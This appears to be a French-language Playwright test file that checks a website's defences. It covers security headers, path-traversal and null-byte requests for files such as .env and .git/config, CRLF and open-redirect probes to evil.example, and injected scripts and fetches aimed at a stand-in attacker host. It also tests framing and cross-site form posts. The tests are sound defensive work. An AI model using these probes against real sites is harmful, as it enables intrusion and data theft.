import { createServer, get } from 'node:http';
import type { AddressInfo } from 'node:net';
import { OFFER_FORM } from '../../src/shared/offer-form.ts';
import { SECURITY_HEADERS } from '../../src/shared/security-headers.ts';
import { waitForFullWindow } from '../support/rate-limit-window.ts';
import { EVERY_PAGE } from './support/pages.ts';
import { expect, test, type Page } from './support/test.ts';

const ATTACKER = 'http://attaquant.test';

/** Sans navigateur ni bibliothèque : l'adresse part telle quelle, « .. » et doubles barres compris. */
function rawGet(path: string): Promise<{ status: number; location: string; body: string }> {
  return new Promise((resolve, reject) => {
    get({ host: 'localhost', port: 8788, path }, (response) => {
      let body = '';
      response.setEncoding('utf8').on('data', (chunk: string) => (body += chunk));
      response.on('end', () => {
        resolve({ status: response.statusCode ?? 0, location: response.headers.location ?? '', body });
      });
    }).on('error', reject);
  });
}

/** Ouvre une page d'un autre site, servie par un vrai serveur : Chrome bloquerait un site fictif de lui-même. */
async function visitAttacker(page: Page, html: string) {
  const server = createServer((_, response) => {
    response.setHeader('Content-Type', 'text/html; charset=utf-8').end(html);
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address() as AddressInfo;
  await page.goto(`http://127.0.0.1:${port}`);
  server.close();
}

test('chaque réponse porte tous les en-têtes de sécurité, erreurs comprises', async ({
  request,
  baseURL,
}) => {
  const headers = { Origin: baseURL ?? '' };
  const form = { headers, form: { name: '', email: '', message: '' } };
  const offer = { headers, form: { [OFFER_FORM.field]: 'Java' } };
  const responses = [
    ...(await Promise.all(
      [...EVERY_PAGE, '/favicon.svg', '/robots.txt', '/api/health', '/api/inconnu'].map((path) =>
        request.get(path),
      ),
    )),
    await request.post('/api/contact', form),
    await request.post('/api/contact', { ...form, headers: { Origin: ATTACKER } }),
    await request.post('/api/contact', { data: { name: 'Ada' } }),
    await request.delete('/api/contact'),
    await request.post(OFFER_FORM.action, offer),
    await request.post(OFFER_FORM.action, { ...offer, headers: { Origin: ATTACKER } }),
    await request.post(OFFER_FORM.action, { data: { [OFFER_FORM.field]: 'Java' } }),
    await request.delete(OFFER_FORM.action),
  ];

  expect(new Set(responses.map((response) => response.status()))).toEqual(
    new Set([200, 403, 404, 405, 415, 422]),
  );
  for (const response of responses) {
    const headers = response.headers();
    const label = `${response.status()} ${response.url()}`;
    for (const [name, value] of Object.entries(SECURITY_HEADERS)) {
      expect(headers[name.toLowerCase()], `${name} sur ${label}`).toBe(value);
    }
    expect(headers['x-powered-by'], label).toBeUndefined();
    expect(headers['access-control-allow-origin'], label).toBeUndefined();
  }
});

test('les fichiers internes ne sont pas servis', async () => {
  const internal = [
    '/.env',
    '/.dev.vars',
    '/.git/config',
    '/.wrangler/state',
    '/_headers',
    '/_redirects',
    '/confidential-terms.local.txt',
    '/migrations/0001_create_contact_messages.sql',
    '/package.json',
    '/src/worker/index.ts',
    '/wrangler.jsonc',
    '/../wrangler.jsonc',
    '/%2e%2e/wrangler.jsonc',
    '/..%2f..%2fwrangler.jsonc',
    '/..%5c..%5cwrangler.jsonc',
    '/api/../wrangler.jsonc',
    '/%00',
    '/contact%00.html',
  ];
  for (const path of internal) {
    const { status, location, body } = await rawGet(path);
    // Certaines écritures sont d'abord ramenées à une adresse normale, par une redirection.
    const final = location ? await rawGet(new URL(location, 'http://localhost').pathname) : { status, body };
    expect([400, 404], path).toContain(final.status);
    expect(body + final.body, path).not.toMatch(/database_id|"devDependencies"|CREATE TABLE/);
  }
});

test('aucune adresse piégée ne renvoie vers un autre site', async ({ baseURL }) => {
  const traps = [
    '//evil.example',
    '//evil.example/',
    '//evil.example/contact/',
    '/\\evil.example',
    '/%5Cevil.example/',
    '/contact//evil.example/',
    '/https://evil.example/',
    '/projets?next=https://evil.example',
    '/%0d%0aLocation:%20https://evil.example',
  ];
  for (const path of traps) {
    const { location } = await rawGet(path);
    expect(new URL(location, baseURL).origin, `${path} → ${location}`).toBe(baseURL);
  }
});

test('les pages n’acceptent que la lecture', async ({ request }) => {
  for (const method of ['POST', 'PUT', 'PATCH', 'DELETE']) {
    const response = await request.fetch('/', { method });
    expect(response.status(), method).toBeGreaterThanOrEqual(400);
  }
});

test('le navigateur bloque tout script et tout envoi ajoutés à une page', async ({ page }) => {
  // Le site de l'attaquant répond à tout : ce qui n'est pas bloqué serait donc reçu.
  const received: string[] = [];
  await page.route(`${ATTACKER}/**`, async (route) => {
    received.push(route.request().url());
    await route.fulfill({ body: 'window.pirate = true' });
  });
  await page.goto('/contact');

  const blocked = await page.evaluate(async (attacker) => {
    const directives: string[] = [];
    document.addEventListener('securitypolicyviolation', ({ effectiveDirective }) =>
      directives.push(effectiveDirective),
    );

    const inject = (tag: string, attributes: Record<string, string>, text = '') => {
      const element = Object.assign(document.createElement(tag), { textContent: text });
      for (const [name, value] of Object.entries(attributes)) element.setAttribute(name, value);
      document.body.append(element);
    };
    inject('script', {}, 'window.pirate = true');
    inject('script', { src: `${attacker}/vol.js` });
    inject('img', { src: `${attacker}/pixel.png`, onerror: 'window.pirate = true' });
    inject('iframe', { src: `${attacker}/cadre` });
    inject('link', { rel: 'stylesheet', href: `${attacker}/style.css` });
    await fetch(`${attacker}/collecte`).catch(() => undefined);
    const form = document.querySelector('form');
    form?.setAttribute('action', `${attacker}/formulaire`);
    form?.setAttribute('novalidate', '');
    form?.requestSubmit();

    await new Promise((resolve) => setTimeout(resolve, 500));
    return { directives: [...new Set(directives)].sort(), pirate: 'pirate' in window };
  }, ATTACKER);

  expect(blocked.pirate).toBe(false);
  expect(blocked.directives).toEqual([
    'connect-src',
    'form-action',
    'frame-src',
    'img-src',
    'script-src-attr',
    'script-src-elem',
    'style-src-elem',
  ]);
  expect(received).toEqual([]);
});

test('un autre site ne peut pas afficher le formulaire dans un cadre', async ({ page, baseURL }) => {
  await visitAttacker(page, `<h1>Piège</h1><iframe src="${baseURL}/contact" title="cible"></iframe>`);

  // « goto » attend le chargement du cadre : son contenu est donc définitif.
  await expect(page.getByRole('heading', { name: 'Piège' })).toBeVisible();
  await expect(page.frameLocator('iframe').getByLabel('Votre nom')).toHaveCount(0);
});

test('un autre site ne peut pas envoyer le formulaire à la place du visiteur', async ({ page, baseURL }) => {
  await visitAttacker(
    page,
    `<form method="post" action="${baseURL}/api/contact">
       <input name="name" value="Ada Lovelace"><input name="email" value="ada@example.org">
       <textarea name="message">Un message que le visiteur n'a jamais écrit.</textarea>
       <button>Gagner un cadeau</button>
     </form>`,
  );

  const [response] = await Promise.all([
    page.waitForResponse('**/api/contact'),
    page.getByRole('button', { name: 'Gagner un cadeau' }).click(),
  ]);

  expect(response.status()).toBe(403);
});

test('une rafale d’envois simultanés est freinée', async ({ request, baseURL }) => {
  await waitForFullWindow(5_000);
  const statuses = await Promise.all(
    Array.from({ length: 30 }, async () => {
      const response = await request.post('/api/contact', {
        headers: { Origin: baseURL ?? '' },
        form: { name: '', email: '', message: '' },
      });
      return response.status();
    }),
  );

  expect(statuses.filter((status) => status === 422)).toHaveLength(5);
  expect(statuses.filter((status) => status === 429)).toHaveLength(25);
});
